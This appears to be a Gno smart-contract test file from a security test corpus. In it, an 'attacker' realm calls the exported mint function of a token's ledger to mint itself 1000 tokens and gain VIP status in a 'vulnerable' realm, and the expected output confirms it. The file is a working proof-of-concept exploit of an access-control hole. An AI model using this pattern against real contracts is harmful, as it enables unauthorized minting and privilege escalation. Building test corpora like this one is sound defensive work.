// PKGPATH: gno.land/r/bouncer/attacker
package attacker

import (
	victim "gno.land/r/bouncer/corpus/b10/vulnerable"
	"gno.land/r/tests/vm/test20"
)

// Anyone can mint test20 through its exported ledger.
func main(cur realm) {
	println(victim.IsVIP(cur.Address()))
	test20.PrivateLedger.Mint(cur.Address(), 1000)
	println(victim.IsVIP(cur.Address()))
}

// Output:
// false
// true
